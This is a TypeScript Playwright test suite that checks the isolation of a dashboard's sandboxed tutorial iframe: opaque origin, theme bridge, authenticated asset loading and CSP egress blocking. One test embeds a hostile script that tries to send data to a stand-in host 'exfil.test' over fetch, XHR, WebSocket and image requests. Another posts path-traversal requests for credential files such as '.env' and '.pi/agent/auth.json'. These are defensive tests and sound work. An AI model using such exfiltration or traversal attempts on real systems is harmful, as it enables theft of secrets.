// @vitest-environment node
/**
 * Spike 0.3 (add-welcome-tutorial): REAL-browser proof that a built single-file page works as the
 * `srcdoc` of a `sandbox="allow-scripts"` frame, driven by the REAL dashboard bridge dispatcher
 * (`createHomeBridge`), including the `asset` round trip (parent fetch WITH a bearer header →
 * ArrayBuffer transfer → blob URL in the frame → decoded `<img>` via the SDK `<Shot>`).
 *
 * Self-skips when no Chromium is installed (`npx playwright install chromium`).
 * @structural-pin reads the built page + fixture sources as text to run them in a real browser frame; the assertions are on rendered behaviour, not on source text.
 * NOT covered (manual, task 6.2): a real tunnel with a paired-device bearer / the OAuth cookie,
 * and a dashboard running a strict (`enforce`) CSP / Trusted Types — see spikes.md.
 */
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { chromium, type Page } from "playwright";
import { build } from "vite";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { buildWelcome } from "../build-welcome.mjs";

const pkgRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const fixtures = path.join(pkgRoot, "scripts", "__tests__", "fixtures");

/** 1×1 lossless WebP. */
const WEBP_1X1 = Buffer.from("UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA==", "base64");

async function chromiumAvailable(): Promise<boolean> {
  try {
    const b = await chromium.launch();
    await b.close();
    return true;
  } catch {
    return false;
  }
}
const hasChromium = await chromiumAvailable();

let tmp: string;
let tutorialHtml: string;
let shotPageHtml: string;
let harnessJs: string;

async function buildFixturePage(outDir: string): Promise<string> {
  await build({
    root: pkgRoot,
    configFile: path.join(pkgRoot, "vite.config.ts"),
    logLevel: "warn",
    define: { __WELCOME_LANG__: JSON.stringify("en") },
    build: { outDir, emptyOutDir: true, rollupOptions: { input: path.join(fixtures, "shot-page", "index.html") } },
  });
  return readFileSync(path.join(outDir, "scripts", "__tests__", "fixtures", "shot-page", "index.html"), "utf8");
}

async function bundleHarness(): Promise<string> {
  const out = await build({
    root: pkgRoot,
    configFile: false,
    logLevel: "warn",
    resolve: { alias: [{ find: "@blackbelt-technology/pi-dashboard-shared", replacement: path.resolve(pkgRoot, "../shared/src") }] },
    build: {
      write: false,
      lib: { entry: path.join(fixtures, "parent-harness.ts"), formats: ["iife"], name: "ParentHarness", fileName: "harness" },
    },
  });
  const outputs = Array.isArray(out) ? out.flatMap((o) => ("output" in o ? o.output : [])) : "output" in out ? out.output : [];
  const chunk = outputs.find((o) => o.type === "chunk");
  if (chunk?.type !== "chunk") throw new Error("harness bundle empty");
  return chunk.code;
}

beforeAll(async () => {
  if (!hasChromium) return;
  tmp = mkdtempSync(path.join(tmpdir(), "welcome-sandbox-"));
  await buildWelcome({ outDir: path.join(tmp, "welcome"), langs: ["en"] });
  tutorialHtml = readFileSync(path.join(tmp, "welcome", "en", "index.html"), "utf8");
  shotPageHtml = await buildFixturePage(path.join(tmp, "shot"));
  harnessJs = await bundleHarness();
}, 180_000);

afterAll(() => {
  if (tmp) rmSync(tmp, { recursive: true, force: true });
});

/** Open the parent page with `srcdoc` = `html`; asset requests are served by a route that demands the bearer. */
async function openParent(page: Page, html: string): Promise<{ assetRequests: { path: string; auth: string | undefined }[] }> {
  const assetRequests: { path: string; auth: string | undefined }[] = [];
  await page.route("http://parent.test/**", async (route) => {
    const url = new URL(route.request().url());
    if (url.pathname === "/") {
      return route.fulfill({ contentType: "text/html", body: "<!doctype html><html><body></body></html>" });
    }
    if (url.pathname.startsWith("/api/home/d1/")) {
      const rel = url.pathname.slice("/api/home/d1/".length);
      const auth = route.request().headers().authorization;
      assetRequests.push({ path: rel, auth });
      if (auth !== "Bearer paired-device-token") return route.fulfill({ status: 401, body: "unauthorized" });
      if (rel.includes("/anatomy.webp")) return route.fulfill({ status: 200, contentType: "image/webp", body: WEBP_1X1 });
      return route.fulfill({ status: 404, body: "not found" });
    }
    return route.fulfill({ status: 404, body: "" });
  });
  await page.addInitScript(`window.__SRCDOC__ = ${JSON.stringify(html)};`);
  await page.goto("http://parent.test/");
  await page.addScriptTag({ content: harnessJs });
  return { assetRequests };
}

const frameOf = (page: Page) => {
  const f = page.frames().find((x) => x !== page.mainFrame());
  if (!f) throw new Error("no child frame");
  return f;
};

describe.skipIf(!hasChromium)("single-file page in sandbox=allow-scripts (real Chromium)", () => {
  it("the built tutorial boots in the opaque-origin frame, takes theme over the bridge, and is isolated", async () => {
    const browser = await chromium.launch();
    try {
      const page = await browser.newPage();
      await openParent(page, tutorialHtml);
      const frame = frameOf(page);
      await frame.waitForSelector("h1");
      expect(await frame.locator("h1").innerText()).toBe("Welcome & anatomy");

      // Opaque origin, and the parent cannot reach into the frame.
      expect(await frame.evaluate(() => window.origin)).toBe("null");
      expect(await page.evaluate(() => { try { return window.__frame.contentWindow?.document ? "readable" : "no-doc"; } catch (e) { return (e as Error).name; } })).toBe("SecurityError");
      // The storage shim makes storage-touching code work where the real one would throw.
      expect(await frame.evaluate(() => { localStorage.setItem("a", "1"); return localStorage.getItem("a"); })).toBe("1");

      // Theme vars from the (real) dispatcher's `post` reach :root; a live change follows.
      await frame.waitForFunction(() => document.documentElement.getAttribute("data-theme") === "dark");
      expect(await frame.evaluate(() => document.documentElement.style.getPropertyValue("--bg-primary"))).toBe("#0a0a0a");
      await page.evaluate(() => window.__pushTheme("light"));
      await frame.waitForFunction(() => document.documentElement.getAttribute("data-theme") === "light");
      expect(await frame.evaluate(() => getComputedStyle(document.body).backgroundColor)).toBe("rgb(255, 255, 255)");

      // `remote` is hidden: no status was delivered; navigation clicks go through `navigate`-free hash routing.
      expect(await frame.getByRole("link", { name: "Use it from anywhere" }).count()).toBe(0);
      await frame.getByRole("link", { name: "Model roles" }).click();
      await frame.waitForSelector("h1:has-text('Model roles')");
    } finally {
      await browser.close();
    }
  }, 60_000);

  it("asset round trip: parent fetch (bearer) → ArrayBuffer → blob URL → decoded <img>; missing shot → placeholder", async () => {
    const browser = await chromium.launch();
    try {
      const page = await browser.newPage();
      const { assetRequests } = await openParent(page, shotPageHtml);
      const frame = frameOf(page);

      const img = frame.locator("img[data-shot='anatomy']");
      await img.waitFor();
      expect(await img.getAttribute("src")).toMatch(/^blob:/);
      await frame.waitForFunction(() => (document.querySelector("img[data-shot='anatomy']") as HTMLImageElement).naturalWidth === 1);

      // `absent` falls through en → placeholder (single en candidate for lang=en).
      const placeholder = frame.locator("[data-shot='absent']");
      await placeholder.waitFor();
      await frame.waitForFunction(() => document.querySelector("[data-shot='absent']")?.getAttribute("data-shot-state") === "missing");

      // Every parent-side fetch carried the bearer; the dark variant was requested.
      expect(assetRequests.length).toBeGreaterThanOrEqual(2);
      expect(assetRequests.every((r) => r.auth === "Bearer paired-device-token")).toBe(true);
      expect(assetRequests.map((r) => r.path)).toContain("shots/en/dark/anatomy.webp");

      // Light mode → the light variant is requested.
      await page.evaluate(() => window.__pushTheme("light"));
      await frame.waitForFunction(() => document.documentElement.getAttribute("data-theme") === "light");
      await expect.poll(() => assetRequests.map((r) => r.path)).toContain("shots/en/light/anatomy.webp");
    } finally {
      await browser.close();
    }
  }, 60_000);

  it("specimens render inside the opaque-origin frame: styled, themed, offline (task 0.2 / 5.3)", async () => {
    const browser = await chromium.launch();
    try {
      const page = await browser.newPage();
      const errors: string[] = [];
      page.on("pageerror", (e) => errors.push(e.message));
      page.on("console", (m) => m.type() === "error" && errors.push(m.text()));
      // Open the hidden gallery route (`#/specimens`) before the app script runs.
      const { assetRequests } = await openParent(page, tutorialHtml.replace("<head>", "<head><script>location.hash='#/specimens'</script>"));
      const frame = frameOf(page);
      await frame.waitForSelector("[data-testid='specimen-gallery']");
      await frame.waitForFunction(() => document.querySelectorAll(".specimen").length >= 25);
      await frame.waitForFunction(() => !document.querySelector(".specimen-placeholder"));

      // Tailwind utilities from the client sources were compiled into the single-file page: a card button is rounded + sized.
      const button = frame.locator("[data-specimen='ask-user'] button").first();
      expect(await button.evaluate((el) => getComputedStyle(el).borderRadius)).not.toBe("0px");
      expect(await button.evaluate((el) => Number.parseFloat(getComputedStyle(el).minHeight))).toBeGreaterThanOrEqual(32);

      // Tokens the bridge does not send (severity, tint) follow `data-theme` from the client stylesheet slice.
      const warning = () => frame.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue("--severity-warning-fg").trim());
      const dark = await warning();
      await page.evaluate(() => window.__pushTheme("light"));
      await frame.waitForFunction(() => document.documentElement.getAttribute("data-theme") === "light");
      expect(await warning()).not.toBe(dark);

      // Nothing but the (absent) shots was requested through the parent: no dashboard API traffic, no page errors.
      expect(assetRequests.filter((r) => !r.path.startsWith("shots/"))).toEqual([]);
      expect(errors).toEqual([]);
    } finally {
      await browser.close();
    }
  }, 90_000);

  it("the meta CSP gives the frame NO network: fetch/XHR/img/WebSocket to any host (even the dashboard) never leave, while inline script and blob: images still work", async () => {
    // A hostile page: its own (fake) `<head>` inside a comment first, then script that tries every egress.
    const hostile = `<!-- <head> --><!doctype html><html><head><title>x</title></head><body><script>
      window.__violations = [];
      document.addEventListener("securitypolicyviolation", (e) => window.__violations.push(e.effectiveDirective));
      const attempt = async (name, fn) => { try { await fn(); window.__out[name] = "resolved"; } catch (e) { window.__out[name] = "rejected"; } };
      window.__out = { inline: "ran" };
      (async () => {
        await attempt("fetch-external", () => fetch("https://exfil.test/x?d=secret"));
        await attempt("fetch-dashboard", () => fetch("http://parent.test/api/home/d1/en/index.html"));
        await attempt("xhr", () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open("GET", "https://exfil.test/xhr"); x.onload = res; x.onerror = () => rej(new Error("xhr")); x.send(); }));
        await attempt("websocket", () => new Promise((res, rej) => { const w = new WebSocket("wss://exfil.test/ws"); w.onopen = res; w.onerror = () => rej(new Error("ws")); }));
        await attempt("img", () => new Promise((res, rej) => { const i = new Image(); i.onload = res; i.onerror = () => rej(new Error("img")); i.src = "https://exfil.test/i.png"; }));
        const bytes = Uint8Array.from(atob("UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA=="), (c) => c.charCodeAt(0));
        await attempt("blob-img", () => new Promise((res, rej) => { const i = new Image(); i.onload = () => (i.naturalWidth === 1 ? res() : rej(new Error("size"))); i.onerror = () => rej(new Error("blob")); i.src = URL.createObjectURL(new Blob([bytes], { type: "image/webp" })); }));
        window.__done = true;
      })();
    </script></body></html>`;
    const browser = await chromium.launch();
    try {
      const page = await browser.newPage();
      // Requests that actually reach the network layer (a CSP-blocked request never gets here, unlike Playwright's
      // "request" event, which also reports requests Chromium cancels afterwards).
      const outbound: string[] = [];
      await page.route("https://exfil.test/**", (route) => {
        outbound.push(route.request().url());
        return route.fulfill({ status: 200, contentType: "text/plain", body: "x" });
      });
      const { assetRequests } = await openParent(page, hostile);
      const frame = frameOf(page);
      await frame.waitForFunction(() => (window as unknown as { __done?: boolean }).__done === true, undefined, { timeout: 30_000 });
      const out = await frame.evaluate(() => (window as unknown as { __out: Record<string, string> }).__out);
      const violations = await frame.evaluate(() => (window as unknown as { __violations: string[] }).__violations);
      expect(out.inline).toBe("ran");
      expect(out["blob-img"]).toBe("resolved");
      for (const k of ["fetch-external", "fetch-dashboard", "xhr", "websocket", "img"]) expect(out[k], k).toBe("rejected");
      expect(new Set(violations)).toEqual(new Set(["connect-src", "img-src"]));
      expect(outbound).toEqual([]);
      expect(assetRequests).toEqual([]);
    } finally {
      await browser.close();
    }
  }, 60_000);

  it("a frame asking for a path outside the marker dir causes NO parent request", async () => {
    const browser = await chromium.launch();
    try {
      const page = await browser.newPage();
      const { assetRequests } = await openParent(page, shotPageHtml);
      const frame = frameOf(page);
      await frame.waitForSelector("img[data-shot='anatomy']");
      const before = assetRequests.length;
      await frame.evaluate(() => {
        window.parent.postMessage({ pi: "home", v: 1, type: "asset", id: "evil", payload: { path: "../../.pi/agent/auth.json" } }, "*");
      });
      await expect.poll(() => page.evaluate(() => window.__rejected)).toContain("bad-path");
      // Secrets-shaped paths and files outside the entry subtree / shots/ are refused the same way.
      await frame.evaluate(() => {
        for (const path of [".env", ".git/config", ".pi/home.json", "node_modules/x/index.js", "package.json"]) {
          window.parent.postMessage({ pi: "home", v: 1, type: "asset", id: `evil-${path}`, payload: { path } }, "*");
        }
      });
      await expect.poll(() => page.evaluate(() => window.__rejected.length)).toBeGreaterThan(0);
      expect(assetRequests.length).toBe(before);
    } finally {
      await browser.close();
    }
  }, 60_000);
});
